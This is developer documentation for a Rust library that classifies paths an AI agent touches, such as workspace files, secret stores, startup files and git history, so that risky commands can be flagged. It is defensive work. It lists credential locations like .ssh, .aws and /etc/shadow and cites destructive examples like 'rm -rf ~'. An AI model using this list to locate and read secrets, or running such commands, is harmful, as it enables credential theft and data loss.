# Core

`milo-guards-core` holds what every guard shares. It depends on nothing but
`std`, and it does no I/O. This page covers the types, the path model, and the
test kit.

## The types

**`Paths`** is the directories a guard judges paths against. Build one with
`Paths::new(cwd, home, workspaces)`; the struct is `#[non_exhaustive]`, so a
field added later does not break a caller. The fields stay public to read.

- `cwd`: where the work happens. Relative paths resolve from here.
- `home`: the user's home directory.
- `workspaces`: the folders the agent may change.
- `protected`: what the caller gates with, such as its own settings and rules.
  Empty from `Paths::new`; add to it with `Paths::with_protected`, which
  takes `Protected` values and can be called again to add more.
- `secrets`: what the caller knows holds a secret on this machine, such as a
  project's `.env`. Empty from `Paths::new`; add to it with
  `Paths::with_secrets`, which takes `Secret` values and can be called again
  to add more.
- `drive_mounts`: the folders this machine's POSIX paths show each Windows
  drive in, as a folder named for its letter: `/mnt` on WSL (or the `root`
  its `automount` setting names), `/` in Git Bash and MSYS2, `/cygdrive` in
  Cygwin. Empty from `Paths::new`; add to it with
  `Paths::with_drive_mounts`, which can be called again to add more.
  `Paths::drive_mount_folders` gives each as the folder core reads it in
  (`//mnt/./` is `/mnt`, `/./` is `/`), so a guard that asks which mounts
  are named reads them as core does.
- `windows_home`: the user's Windows home directory, on a machine whose
  `home` is not one (WSL), spelled `C:\Users\me` or `/mnt/c/Users/me`.
  `None` from `Paths::new`; set it with `Paths::with_windows_home`.

- `links`: the links the caller has resolved, a `Links`: the list of each
  `Link`, shared by every copy of the `Paths`, and the tree of their names
  a guard builds from it (see [Links](#links)). Empty from `Paths::new`;
  add to it with `Paths::with_links`.

`drive_mounts` and `windows_home` say how this machine spells another
system's drives, which the guard cannot read from the disk (see [Drive
mounts](#drive-mounts)), and `links` what the disk's links point to (see
[Links](#links)). A caller that knows nothing of them passes nothing, and
every answer is what it was. `Paths::as_spelled` gives the same directories
without any of them (`None` when none is named), and
`Paths::mounts_alone` the same with the links dropped and the mounts and
the Windows home kept (`None` unless links and one of those are named);
`Paths::also_judged_on` lists the two that are named. Every guard judges its
input on the given directories and on each of those, and keeps every
finding of each, so naming them never makes an answer less serious, and a
link never takes away what a mount says.

**`Link`** is a link and where it points: a plain struct `{ path, target }`,
built with `Link::new(path, target)`, or `Link::unknown(path)` for a link the
caller found and could not read (`target` is `None`). `path` is spelled the
way the workspace folders are; one that starts with `~` is read from the home
directory, any other relative one from the first workspace folder (the home
directory when there is none), never from the working directory, which a
caller may change from call to call. An empty `path` names nothing. `target`
is the text the link holds, absolute or relative to the folder the link is in
(`../../.ssh`), spelled as the machine spells paths: a POSIX path on a POSIX
machine, a link on a drive WSL mounts included (a Windows path with its drive
is read too there, as a link Windows made holds), and a Windows path on
Windows, where the raw forms a junction holds (`\??\C:\x`, `\\?\C:\x`) are
read. It has no kind: a link to a file and a link to a folder are followed
the same way.

**`Links`** is the list and the tree, opaque but for the list (`as_slice`,
`iter`, `len`, `is_empty`). The tree is built the first time a guard judges
with the directories, and kept with the list for every later call and every
copy; it is built for every field of `Paths` but the working directory, so a
caller that changes `cwd` from call to call reads the same tree. A builder
(`with_protected`, `with_secrets`, `with_drive_mounts`, `with_windows_home`,
`with_links`) builds it again on first use; a guard handed `Paths` whose
other fields were set by hand since builds its own for each call. Naming
links one at a time (`with_links([link])` in a loop) costs what naming them
in one call does.

**`Protected`** is a path, the words a reason calls it by, and whether it is a
file or a folder (`kind`, a `ProtectedKind`): a plain struct
`{ path, words, kind }`, built with `Protected::file(path, words)` or
`Protected::folder(path, words)`. The caller knows which it protects, and that
costs the guard no I/O; only a folder has something below its name, which is
what a pattern is read by (below). `words` is a `Cow<'static, str>`, built
from a `&'static str` or a `String` alike (`impl Into<Cow<'static, str>>`), so
a caller with words read from its own config leaks nothing. It follows the verb
of a reason (`the agent's settings`: "deletes the agent's settings"). A guard never names
its caller, so the caller passes in the files it gates with, and neither core
nor any guard knows what they are.

**`Secret`** is the same shape for a secret: a plain struct
`{ path, words, kind }`, built with `Secret::file(path, words)` or
`Secret::folder(path, words)`, its `kind` a `ProtectedKind` (one enum says
"a file or a folder" for both). Core's table of secret places is fixed (keys,
cloud logins, the system's password hashes); a project's own `.env`, a token a
tool keeps in the workspace, a browser's cookie store or a password vault are
not in it, and only the caller knows where they are on its machine. `words`
follows "reads" in a reason, in the voice of `your SSH keys`:
`Secret::file("/home/me/work/app/.env", "the project's environment file")`
gives `reads the project's environment file`. It is a path, never a bare file
name: a name alone (`.env` anywhere below the workspace, a file that does not
exist yet) is not something a caller can name here.

Paths are judged by how they are spelled, so these must be spelled the way the
paths being judged will be. Give them absolute, and either all canonical or
all as the user wrote them. A protected path is spelled the same way as the
workspace, and so is a secret the caller names. A relative `cwd` puts every
relative path outside the workspace. So does a `cwd` read through a symlink (`/private/tmp/...`) when
the workspace is spelled without it (`/tmp/...`). With no workspace at all,
every path is outside.

**`Assessment<R>`** is the answer: `Safe`, or `Risky(Vec<Finding<R>>)` with
every finding, in the order the input reads. `is_safe()` and `findings()` read
it. `findings()` is empty when the answer is safe. As a guard builds it, a
`Risky` always holds at least one finding: a guard that found nothing answers
`Safe`. The type is `#[must_use]`, so ignoring an answer is a warning.

**`Finding<R>`** is one reason something is risky. It is a plain struct, so a
caller can build one:

- `rule`: the rule that found it.
- `reason`: what it would do, in a few plain words a permission prompt can
  show, such as `deletes your home directory`.
- `target`: the part of the input it is about, as written, where there is one,
  such as `~`.
- `instead`: what to do instead, in the same voice as `reason` (one short
  sentence, no trailing period), where there is a real way out, such as
  "stash the changes first (`git stash`)" beside `throws away uncommitted
  changes`. `None` where there is no safe general advice, as for a line that
  runs as root. A guard sets it only where it has one; the file, URL and
  secrets guards have none yet.

`Finding` is not `#[non_exhaustive]`: every guard builds one in its own crate,
and a caller may build one by hand (in a test, say), which a struct literal
does plainly. So a field added later breaks the code that builds one, as
`instead` did; nothing is released yet, so that costs no shim.

**`RuleName`** is a trait that a guard's enum of rules implements. The enum is
the guard's, and each guard calls it `Rule`; the trait is not called `Rule` so
the two never clash where both are in scope, as at the front door's root. The
trait asks for `Copy + Eq + Hash + Debug + 'static`, the list `ALL` of every
rule, and `name(self) -> &'static str`: the rule's stable name on the wire. It
provides `from_name(&str) -> Option<Self>`, the inverse, for a caller that reads
rule names from its own policy config. It is for generic code, such as the test
kit. A guard's enum also has an inherent `name` and `ALL`, so a caller that
holds the enum imports nothing.

- A wire name is `snake_case`: `delete`, `wipe_disk`, `git_history`.
- It never changes once a caller uses it, whatever the variant is called in
  code. To change what a rule means, add a new rule.
- Each guard tests that its names are what its page says (`tests/names.rs`),
  and core's `testing::check_rule_names` holds the rest for every guard: `ALL`
  lists each rule once, the names are unique and `snake_case`, and `from_name`
  gives each rule back.

A reason is for a person. A wire name is for a program. A caller matches on
the rule and shows the reason.

The types `Assessment` and `Finding` do not bound their rule type, so they work
for any type; the test kit asks for `RuleName` where it needs the names.

### Shared reasons

The shell guard reads the code a line hands an interpreter, and the script
guard judges the same code directly, with the shell guard's rule names and
reasons. The words they share (`runs code the guard does not read`,
`is too long to read`, `delete inside the workspace, or ask the user`, and the
rest) are `pub const`s of core's `reasons` module that both guards use, so the
two cannot drift apart; the front door's `agree` tests still compare the
answers.

## The path model

The path model answers one question: where does this path land, and so what
does touching it mean? The answer is a **`Place`**.

| Place | Meaning |
| --- | --- |
| `Inside` | Inside a workspace folder. The agent's to change. |
| `Temp { exact }` | A temporary directory itself, or a path under one. |
| `Null` | A device that discards or echoes: `/dev/null`, `NUL`. |
| `Session(kind)` | What lives only as long as the shell session: PowerShell's `Env:` and `Variable:` drives, the session's environment and variables; `kind` is a `SessionKind` (`Environment`, `Variables`), whose `words()` are the words of a reason. |
| `Workspace { exact }` | A workspace folder itself, or a folder holding one. |
| `Home { exact }` | The home directory itself, or a folder holding it. |
| `Top(kind)` | The root of a disk, a system folder, or a top-level folder; `kind` is a `TopKind` (`DiskRoot`, `System`, `TopLevel`), whose `words()` are the words of a reason. |
| `Sensitive(words, kind)` | Keys, credentials, shell startup files, the repository's history, and the secrets the caller names in `Paths::secrets` (with `Secret` and the caller's words); `kind` is a `Sensitivity`. |
| `Protected(words)` | A path the caller named in `Paths::protected`, in the caller's words. |
| `Disk` | A disk device. |
| `Registry` | The Windows registry. |
| `Outside` | Anywhere else beyond the workspace. |
| `Unknown` | Known only when the input runs. |

`harmless()` says whether touching a place is the agent's own business: inside
a workspace, a temporary file, the null device, or the session's own
environment and variables. `Protected` is never
harmless. `words()` gives the place in
the words of a reason, so a rule can say `deletes {words}`.

`Place` is exhaustive, like `Sensitivity`: a place added later must break each
caller's `match` at compile time, so the caller decides what it means rather
than a fallback arm reading it as harmless. It is `Clone`, `Eq` and `Hash` but
not `Copy`: `Sensitive` and `Protected` carry the caller's words as a
`Cow<'static, str>`, so a caller that must keep one clones it. `into_words()`
gives the words owned, the caller's own as it gave them.

**`Sensitivity`** says what touching a `Sensitive` place means, so a guard can
tell reading a key from reading a startup file without matching on the words:

| Kind | What it is | A read | A write |
| --- | --- | --- | --- |
| `Secret` | A key or a credential: SSH, GPG, cloud and registry logins, keychains, the system's password hashes and host keys, and what the caller names in `Paths::secrets`. | Exposes it. | Replaces it. |
| `Startup` | A file that runs, or sets how something runs, later: shell startup files, git's settings, the PowerShell profile, what Windows, macOS and a desktop start at login, and a workspace's own files that a tool runs on its own. | Harmless. | Plants a command. |
| `History` | The repository's history: a workspace's own `.git`. | The agent's everyday work. | Loses work. |

`Sensitivity` is exhaustive too: what a read of each kind means is
a guard's policy, so a kind added later must break each guard's `match` at
compile time instead of falling into a fallback arm that reads it as harmless.

`Resolver::new(&Paths)` builds a resolver. `flavour()` says how paths are
spelled on the machine `Paths` describes: `Windows` when the home directory is
a Windows path (a drive, a share), `Posix` otherwise. `place(path, flavour)` says where a
path lands. `key(path, flavour)` gives a string that is the same for two
spellings of one file, which a guard uses to notice a script that a line both
writes and runs. It is `None` when the path is not one definite file: a device
or a wildcard.

### What a path is

Core takes a path that is already spelled out as text. It does not know what
shell, tool or language the text came from. Two things come with it.

**A `Flavour`**, `Posix` or `Windows`, says how the text is spelled.

- `Posix`: `/` separates. A backslash or a colon is part of a file name.
- `Windows`: `/` and `\` separate. A path can start with a drive letter
  (`C:`) or a share (`\\server\share`). Names compare without case. The
  names Windows keeps for a device (`NUL`, `CON`, `AUX`, `PRN`, `COM1`,
  `LPT1`...) and `\\.\` are devices.

The flavour follows the system the path will be used on, not the host the
guard runs on. That is why a Windows line is judged the same on every host.

**A `Spelling`** says where the text starts. `Plain(text)` is a path as
written, absolute or from the working directory. `Home(rest)` is the part
below the home directory, however it starts. A guard whose input has a way to
say "my home" (`~` in a shell) gives core `Home` and keeps the syntax to
itself.

### What core judges

- `.` and `..` are applied. A `..` at the top is dropped.
- A path is compared with the directories in `Paths`: the home directory, the
  workspaces, the temporary folders, the system folders, and a list of
  sensitive places. The list is of places known to hold something, not a
  proof that nowhere else does:
  - under the home directory, with a `Sensitivity` each: keys and credentials
    (`.ssh`, `.gnupg`, `.aws`, `.azure`, `.kube`, `.docker`, `.netrc`,
    `.git-credentials`, `.npmrc`, `.pypirc`, `.vault-token`, `.oci`,
    `.password-store`, `.config/gh`, `.config/gcloud`, `.cargo/credentials*`,
    `.pgpass`, `.my.cnf`, `.s3cfg`, `.gem/credentials`, `.m2/settings.xml`,
    `.terraform.d/credentials.tfrc.json`, `.config/rclone`, `.config/op`,
    `.config/sops/age`, `.config/hub`, keyrings, macOS keychains, GitHub CLI,
    gcloud and GnuPG under `AppData\Roaming`, Windows saved logins, vaults and
    encryption keys) are `Secret`; shell startup files, `.gitconfig`,
    `.config/git/config`, fish's config, the PowerShell profile (also under
    `.config/powershell` and `OneDrive\Documents`), `Library/LaunchAgents`,
    `.config/autostart`, `.config/systemd/user` and the Windows Startup folder
    are `Startup`;
  - the same places in any other user's home directory and in the root
    user's (`/root`, `/var/root`). The folders under `/home`, `/Users` and
    `C:\Users` are always homes, and so are the entries of the folder that
    holds this home directory, whatever this user's own home is (`/root`,
    `/var/lib/ci`);
  - the system's own secrets, as `Secret`: `/etc/shadow` and its kin, the
    host SSH keys, private TLS keys, WireGuard and Kerberos keys, saved
    network passwords, the macOS keychains and password database (under
    `/private` too), a container's `/run/secrets` and `/var/run/secrets`, the
    memory a system keeps on disk (`/var/vm`, `sleepimage` and the swap files),
    and on Windows the account database in
    `System32\config`, the DPAPI keys and `ProgramData\ssh`.

  A workspace's own `.git` is `History`.
  - **A workspace's own files that a tool runs on its own** are `Startup` for a
    write (see `startup` below), and not for a read or a delete, which stay the
    agent's own: `.vscode/tasks.json`, `.vscode/launch.json`,
    `.vscode/mcp.json`, `.vscode/settings.json`, any `*.code-workspace`,
    `.zed/tasks.json`, `.cursor/mcp.json`, `.mcp.json`, the folder
    `.idea/runConfigurations`, `.envrc`, `mise.toml`, `.mise.toml`,
    `mise.local.toml` and `.mise.local.toml`, the folders `.husky` and
    `.githooks`, `.pre-commit-config.yaml`, `lefthook.yml` and
    `lefthook.yaml` (also with a leading dot or `-local`), the folders
    `.github/workflows`, `.github/actions`, `.gitea/workflows`,
    `.forgejo/workflows`, `.woodpecker`, `.circleci` and `.buildkite`,
    `.gitlab-ci.yml`, `.woodpecker.yml`, `.travis.yml`, `.drone.yml`,
    `Jenkinsfile`, `azure-pipelines.yml`, `bitbucket-pipelines.yml`,
    `.gitpod.yml`, the folder `.devcontainer` and `.devcontainer.json`, and
    the hook and server configurations of other agent tools that run a command
    of their own: `.cursor/hooks.json`, `.windsurf/hooks.json`,
    `.claude/settings.json`, `.claude/settings.local.json`,
    `.gemini/settings.json`, `.codex/config.toml`, `.roo/mcp.json`,
    `.amazonq/mcp.json`, `.kiro/settings/mcp.json`, the folders `.kiro/hooks`
    and `.continue/mcpServers`. Each is found at any depth
    below a workspace folder, as a `.git` is, and anything below a folder on
    the list counts. A file that only runs when someone types the command
    (`Makefile`, `justfile`, `package.json`, `.cargo/config.toml`,
    `.vscode/extensions.json`) is not on it. A `*.code-workspace` is a suffix,
    not a name: a name that ends so (by the widest fold, and on Windows by its
    short name, `PROJ~1.COD`) counts wherever it is. Names compare as the sensitive
    places do: without case on every host, by the widest fold, and on Windows
    by short name (`VSCODE~1\TASKS~1.JSO`, `GITHUB~1\WORKFL~1`, `ENVRC~1`,
    `LEFTHO~1.YML`) and without the trailing dots and spaces Windows drops.
    They are matched against the whole path, the names above the workspace
    folder included, as for `.git`. A path that is already something else (the
    repository's history, a protected path, a key, beyond the workspace, a
    temporary folder) keeps its own place.
  - **A workspace that holds a sensitive place does not make it the agent's.**
    When the home directory is the workspace (or a folder above it, or
    another user's home), `.ssh/id_rsa` is `Secret` and `.git` stays
    `History`; only a workspace inside a sensitive folder
    (`~/.docker/proj`) keeps its own paths `Inside`. A sensitive place is
    also judged before a temporary folder.
- Windows paths compare without case. POSIX paths compare with it, except
  the home directory, the sensitive places, protected paths and the secrets
  a caller names, which compare without case on every host: a macOS file system ignores it, and a name that
  differs only by case is the same folder there. Case is the widest fold
  there is, the Unicode simple fold of each character, as APFS reads it: the
  long s `ſ` is an `s`, the Kelvin sign `K` a `k`, the Ångström sign `Å` an
  `å`, the Ohm sign `Ω` an `ω` and the capital sharp s `ẞ` a `ß` (`.ſsh` is
  `.ssh`). NTFS does not fold the signs. So the wide fold is used only where
  matching too much fails closed: the home directory, the sensitive places,
  protected paths, the secrets a caller names and `.git`. Those places also
  compare in either canonical spelling (Unicode's canonical equivalence: `é` as one character, or as `e`
  and a combining accent, which APFS and HFS+ open as one name), from the
  Unicode 17.0 tables in `src/canonical/` (one file per table); names whose marks differ stay
  apart. The workspace and the temporary folders compare
  as spelled on POSIX and by ASCII case on Windows, where matching too much
  would make another folder the agent's own: `C:\Users\me\worK` is not the
  workspace `C:\Users\me\work`.
- A name is also its Windows 8.3 short name, in the home directory, the
  sensitive places and the secrets a caller names as for a protected path: `C:\Users\CAMILO~1\SSH~1\id_rsa`
  is `C:\Users\Camilo Azula\.ssh\id_rsa`. A POSIX name has no short form.
- macOS's links to the root are read: `/System/Volumes/Data/...`,
  `/Volumes/Macintosh HD/...` and `/Volumes/Macintosh HD - Data/...` are
  `/...`, as often as they come. Where matching too much fails closed (a
  secret, the home directory, another user's home, a protected path) they are
  dropped on every system, which costs noise: `/Volumes/Macintosh HD/etc/shadow`
  is a secret on Linux too. For the workspace and the temporary folders they
  are dropped only on a Mac (a home directory under `/Users`, or root's,
  `/var/root` or `/private/var/root`): elsewhere those paths do not exist, a
  write to one creates folders, and it is not the workspace's. Every path is made absolute first (`~`
  and `..` applied, the working directory prepended), and then the links are
  dropped, so `../../../../System/Volumes/Data/Users/me/.ssh` and `~/../..`
  spellings are read as `/Users/me/.ssh`. Their names compare as a Mac's file
  system does, by the widest fold: `/Syſtem/Volumes/Data` is the same folder.
- A protected path, and anything under it, is `Protected`. **Protected wins over
  the workspace**, and over a temporary folder: a protected file inside a
  workspace folder is `Protected`, not `Inside`, because the caller named it on
  purpose. Only a device and the home directory itself (or a folder holding it)
  are judged before it. It is its own place, not `Sensitive`, so a guard can
  tell a caller's own files from keys and a caller can decide differently for
  each. Like everything here it is spelling alone: the caller spells a
  protected path the way it spells the workspace, and a symlink to one is
  judged by its own name.
  - **A verdict that would otherwise be harmless is checked again against the
    protected paths**, and a protected path wins when the path holds one (is
    an ancestor folder of it) as well as when it is one or under one: a
    delete of `conf` is a delete of the protected `conf/app/x.yaml`. A verdict
    that is already risky keeps its own place and words, so `rm -rf ~` still
    says it deletes the home directory and `rm -rf .` at the workspace root
    says the workspace; a path that is a protected one, or under it, is the
    exception, since it is the caller's file whatever else it is (a protected
    file in the home directory is `Protected`, not `Outside`). This
    replaces an earlier choice not to cover a folder holding a protected path.
  - **A write into a folder is not a write of what it holds.**
    `Resolver::place_into` is `place_hidden` without the holding rule, for a
    path something is written into (a copy's destination, a redirect's
    target), and it answers `Sensitive` with `Startup` for a workspace's own
    file that a tool runs on its own, which no other question does: `cp a.txt conf/` and `touch conf/new.txt` stay the agent's own
    beside a protected `conf/app/x.yaml`, while a write to the protected path
    or a pattern that picks it is still protected. The shell guard asks it for
    writes and `place_hidden` for everything else. A copy, move or link into a
    folder puts each file at its own name there, so the shell guard also
    judges that landing path (the destination plus the source's last part,
    a pattern for a wildcard or unknown source, both readings of a
    destination that may be a file or a folder): `cp x.yaml conf/app/` writes
    the protected `conf/app/x.yaml`, and `cp *.yaml conf/app/` can. A
    recursive copy or mirror (`cp -r`, `-R`, `-a`, `rsync -a`, `Copy-Item
    -Recurse`, `robocopy /E`, `xcopy /s`) can replace anything below its
    destination, so there the full `place` is used, holding rule included.
    What other rules own stays theirs: `rsync --delete` and `robocopy /MIR`
    delete through the delete rule. A recursive copy onto the workspace
    itself, an archive unpacked into a folder and a patch applied in one
    replace what the folder holds too, which `holds_protected` answers for
    the workspace and a temporary folder as well (`cp -r tmpl/. .`).
  - **Names compare without case on every host**, not only Windows: a macOS
    or Windows file system ignores it, and the caller names a path as it
    knows it. A protected name is also matched, on Windows, by its 8.3 short
    name (`AGENT~1` for `.agent`, `SETTIN~1.YAM` for `settings.yaml`, or two
    characters, four hex digits and `~1`), the way a workspace's `.git` is,
    from one rule for both. A POSIX name has no short form.
  - **A pattern that can pick a protected path or a folder holding it is
    protected.** The pattern's parts, from its first wildcard part, are matched
    against the path's names below the folder the pattern starts in, one for
    one, without case (`set*` and `*.yaml` pick `repo/settings.yaml`, `.a*`
    picks `repo/.agent` where wildcards match hidden names, `AGENT~*` picks
    `.agent` on Windows). A pattern that reaches the path, or goes below a
    protected folder (`cfg*/x`), picks it, and wins over any place
    but the workspace or a temporary folder itself. One that stops at a folder
    holding it picks that folder (`c*` for `repo/conf/app/x.yaml`), which
    counts only where the verdict would be harmless. A part of two or more
    stars alone may stand for any number of names a `*` could match, the
    protected name itself included, and all the rest when it is the last part
    (`**/x.yaml`, `conf/**`). **Only a folder lets a pattern go below the
    protected name**: the stars can take a protected folder `cfg` and what
    follows goes into it, so `**/*.rs` and `**/rules` are protected, and so is
    `*/x` for a protected folder `conf`; a protected file is matched only as
    the last part, so with a protected file `conf/app/x.yaml`, `**/x.yaml` and
    `conf` are protected but `**/y.yaml`, `**/*.rs` and `**/*.pyc` are not.
    The holding rule (ancestor folders) and the landing rule for a copy apply
    to both kinds. **The two mistakes fail differently.** A folder marked as a
    file opens patterns below its name: with `cfg` a folder marked as a file,
    `c*/rules` and `**/rules` come back safe. A file marked as a folder only
    adds noise: `**/*.rs` is a finding. So when the caller is unsure, it
    should say `folder`. This is why the caller says which it protects, and why
    there is no constructor that does not: without it every `**/<name>` would
    be a finding wherever a protected file exists. A catch-all at the workspace root is
    still the workspace. Without this a glob inside a workspace would reach a
    protected file that its spelling does not name.
- A secret the caller names (`Paths::secrets`), and anything under it, is
  `Sensitive(words, Secret)` in the caller's words. **A named secret wins over
  the workspace**, a temporary folder and core's own places, as a protected
  path does, because the caller named it on purpose: a named `.env` inside a
  workspace folder is a secret, not `Inside`. Only a device, the home
  directory itself (or a folder holding it) and a protected path are judged
  before it.
  - **It is compared as a protected path is**: without case on every host, by
    the widest fold, in either canonical spelling, by its Windows 8.3 short
    name (`ENV~1` for `.env`), without the trailing dots and spaces Windows
    drops, and with a Mac's links dropped on every system. A Mac also links
    `/tmp`, `/var` and `/etc` into `/private`, so a named secret and a
    protected path under one of those is looked up under both spellings, on
    every system: each is kept as two entries, `/tmp/s/token` and
    `/private/tmp/s/token`, and a path is judged as spelled against either,
    so a pattern picks either (`/private/*/s/token`, `/priv*/tmp/s/token`)
    and a folder named `/private` itself still holds every path below it.
    That is the lookup of those two alone, since core's own secrets are
    listed under both spellings and a workspace or a temporary folder keeps
    its own.
  - **A bracket or a star may be a character of its name.** A pattern part is
    matched against a named or a protected name by the pattern, and also as
    the name itself spelled out: a shell hands a pattern that matches nothing
    on as written, and a quoted, escaped or literal path parameter is that
    name, so `app/[id]/secret.json` names the secret at that path, as a
    pattern and as a literal: `place` answers the secret for a pattern that
    spells one out, `named_secret` reads a path literally for the same
    reason, and `named_protected` gives a protected path read so, which a
    file guard asks of its one literal path. The comparison of the name
    spelled out is made only where a protected or a named path has a `[`, a
    `*` or a `?` in it; elsewhere it gives nothing the pattern does not.
  - **It is read as core's own secrets are**, not as a protected path: a
    folder that holds one is not one (a delete of `app` is not a delete of
    `app/.env`), and a pattern that can pick one does not change `place`
    (`.e*` in the workspace stays the workspace's). `picks_secret` gives its
    words for a pattern that can pick it (the caller's before core's), and
    `reaches_secret` reaches it from a pattern or from a folder read whole
    (the workspace that holds it). As for a protected path, only a folder has
    something below its name for a pattern to go into.
  - **A path both protected and secret is `Protected`**, so a write or a
    delete of it keeps the protected finding, in the protected path's words,
    as before the caller named the secret; `named_secret` gives the secret's
    words for it, and a guard asks it wherever a read lands on a protected
    path, so the read is still a read of the secret. Naming a path twice so
    loses no finding: the file guard's write is `write_protected` and
    `write_sensitive` and its read `read_secret`, and the shell guard's write,
    move or delete is `overwrite` or `delete` in the protected path's words
    and its read or send `read_secret` or `send_secret` in the secret's,
    through a pattern too (the guard asks `picks_secret` for a pattern, whose
    place is `Protected`). The other order (the secret first) would have
    turned a write's `write_protected` into `write_sensitive`, and a caller
    that refuses the one and asks on the other would have let through less
    than it said; so the secret is a second fact a guard asks for, never
    instead of the protected one.
  - A workspace that holds a named secret, or is under one, is not clear
    (`cwd_is_clear`): a plain name there may be the secret.
  - With no secret named, every answer is what it was.
- Windows names are normalised before they are compared, so a spelling that
  Windows resolves to a protected name is judged as that name. Core does this
  in the `Windows` flavour only; a POSIX name keeps every character. `.` and
  `..` are applied first, as Windows does, and then:
  - **The last part** loses every trailing dot and space, so `.git.` and
    `.git ` are `.git`, and `notes.txt.` is `notes.txt`. Only a plain space
    (U+0020) counts: a no-break space (U+00A0) or an ideographic one (U+3000)
    is part of the name.
  - **A part before the last** loses one trailing dot, and nothing else, so
    `.git.\objects` is `.git\objects`.
  - **A part with a wildcard** is judged as written, except where it could
    reach `.git` (see `glob::reaches_git` below): there it is also trimmed
    like any other part, the last part of all losing every trailing dot and
    space (`*git.` and `'*git '` are `*git`) and one before it one dot. A
    part that only trimming makes a catch-all (`*.` is `*`) is not taken as
    the whole folder, which the resolver judges for a catch-all as written:
    it matches `.git`, so `del *.` and `del /s /q "*.* "` are judged as
    taking the repository's history.
  - **Short names.** A part directly in a workspace folder that is `GIT~N`, or
    `GI`, four hex digits and `~N` (the form Windows hashes a name to once
    names collide), may be the 8.3 short name of `.git`, which drops the dot.
    It is judged as the repository's history. Any other `NAME~N` is a plain
    name (`PROGRA~1`, `GITHUB~1`), as is a `GIT~1` deeper down, like a `.git`
    there. A pattern that can match such a name is read the same way (see
    `glob::reaches_git` below).
  - **Known only when it runs.** The path is `Unknown`, since the spelling
    does not say which name it is, when a part:
    - holds a `:` below the drive or share in a part before the last: a
      stream of nothing a name can be told of. The drive
      (`C:`), the share and the devices (`NUL:`) are read first; a shell's own
      provider prefix (`HKLM:`) is the shell's, read before the path reaches
      core. One letter and a colon is a drive, as Windows reads it. A stream
      on the last part is no such path: it is judged where the path before it
      lands (a stream of a file is that file to read, write or run, and one of
      a folder is in that folder); a stream of nothing, of dots and spaces or
      of a device is known only when it runs, and so is a name with a wildcard
      before its first colon, which may be the pattern of a PowerShell drive's
      name, not a stream;
    - is on a drive's own working directory, on a drive other than the
      working directory's (`D:x`, `D:`: a letter, a colon and no separator).
      Which folder that is depends on the process. On the drive the working
      directory is on it is relative to it (`C:..\..\.ssh` from
      `C:\Users\me\dev\repo` is the home directory's `.ssh`), and `C:\x` with
      its separator is the drive's root;
    - is nothing but dots and spaces, and not exactly `.` or `..`
      (`...`, `. `, `.. `), wherever it is;
    - is before the last and still ends in a dot or a space once its one
      trailing dot is gone (`x `, `x..`, `x .`, `repo \x`). A path that ends
      in a separator has its last name before the last part, so `.git \` is
      one of these.
- A part with a wildcard (`*`, `?`, `[`) stands for one entry, so a `..` after
  it still climbs: `src/*/../../x` is outside `src`. What a pattern matches
  lies in the folder before its first wildcard part. `glob::shape` says how
  much of it: a pattern whose last part is a catch-all (`*`, `?*`, `*/*`)
  takes the whole folder, a pattern that picks names (`*.log`) touches files
  inside it, and a part that starts with `.` can match `.git`.

  A PowerShell or cmd wildcard also matches a name's leading dot, so on the
  `Windows` flavour a wildcard part directly in a workspace folder can pick
  `.git` (`*git`, `?git`, `????`), and the resolver answers the repository's
  history for it. `glob::reaches_git` tells it. The first wildcard part must
  match `.git`. When it is the last part (and not a catch-all as written, which is
  the whole folder) it takes `.git` itself. When more follows, the next part
  must match one of `.git`'s own entries (`HEAD`, `config`, `index`,
  `objects`, `refs`, `hooks`, `info`, `logs`, `packed-refs`, `modules`, `lfs`,
  `worktrees`, `shallow`, `ORIG_HEAD`, `MERGE_HEAD`, `rebase-merge`,
  `rebase-apply`, `sequencer`): `*\objects`, `*\modules` and `????\HEAD` reach
  it, `*\bin` and `*\obj` do not. Only the part after the one that matches
  `.git` is read, so `*\logs` or `*\config` at the workspace root is judged
  risky even if the `*` picks a folder of that name that is not `.git`; that
  is accepted as rare. On `Windows` each part read is also trimmed as a
  name is (the pattern as written is tried too), so `*git.`, `'*git '` and
  `*\objects.` reach it, and a part that can match `.git`'s 8.3 short name
  counts as matching `.git` (`GIT~?`, `*~1`, `GI????~1`; `PROGRA~?` and
  `GITHUB~?` do not): cmd matches short names, PowerShell does not, but the
  resolver does not know the shell, and a literal `GIT~1` is judged
  the same way. The hashed form (`GI`, four hex digits, `~N`) exists only
  once `GIT~1` to `GIT~4` are taken, so a pattern matches it only when it
  holds a literal `~` (`GI????~1`, `*~1`); `*2024*`, `*a*` and `*cafe*` stay
  ordinary patterns. A pattern with no `~` (`GI*`, `git*`, `*1`) matches no
  short name: PowerShell has none, and `cmd` skips a folder that a wildcard
  matches. Deeper than the workspace
  folder (`src\*git`, `src\*\bin`) only the workspace's own `.git` is the
  model's to protect, so they stay the agent's. On the `Posix` flavour a
  wildcard does not match a leading dot, so `*git` and `?git` pass, unless
  the caller says hidden names match: `Resolver::place_hidden(path, flavour,
  hidden)` reads the pattern as the `Windows` flavour does (`place` is the same
  with `hidden` off). A shell guard sets it from the line, for a shell that
  has switched on bash's `dotglob`, zsh's `globdots`, or a non-empty
  `GLOBIGNORE`; it changes nothing on `Windows` or for a path without a
  wildcard. Only the leading dot changes: case and `[!x]` negation still read
  as POSIX. Under a workspace folder `*git`, `?git`, `*.*` and `*/objects`
  then reach the repository's history.

  `glob::matches` is the matcher behind it: one pattern part against one name
  (`*`, `?`, `[...]`, ranges). On `Windows` it reads PowerShell's rules, with
  no negation in a class (`!` and `^` are members, so `[!.]git` matches
  `.git`) and a backtick making the next character itself, and compares
  names without case by the Unicode case of each character, class members
  included (a dotless `i`
  counts as `i`). On `Posix` `[!x]` and `[^x]` negate and case counts, and a
  class holds POSIX classes: `[[:alpha:]]`, `[[:punct:]]` and the rest are
  read (`[[:punct:]]git` and `[.[:alpha:]]git` match `.git` with `hidden`).
  An unknown class name, `[=a=]`, `[.a.]`, and a range that starts or ends on
  one are not read exactly, so that bracket takes any character, a leading dot
  included (a pattern that reads wider is a risk, never a false safe). zsh
  has no `[.x.]` or `[=x=]` elements: there `[` and `.` or `=` are plain
  members and the first `]` closes the bracket, so `[[.x.]*git` is one class
  and `*git`, and it matches `.git`; bash, with no `]` left, reads a plain `[`
  and the class `[.x]`. A `Posix` pattern is read both ways and matches a
  name when either reading does. A
  `[` that nothing closes is a plain `[`, and a long run of them is read in
  linear time: a `[` after the last `]` is plain without a scan, and a scan
  that fails marks the places it stepped on, so the next `[` stops at the
  first (a bracket whose only `]`s close `[:a:]` elements is such a run). Its
  `hidden` flag says whether a wildcard may match a leading dot; the resolver
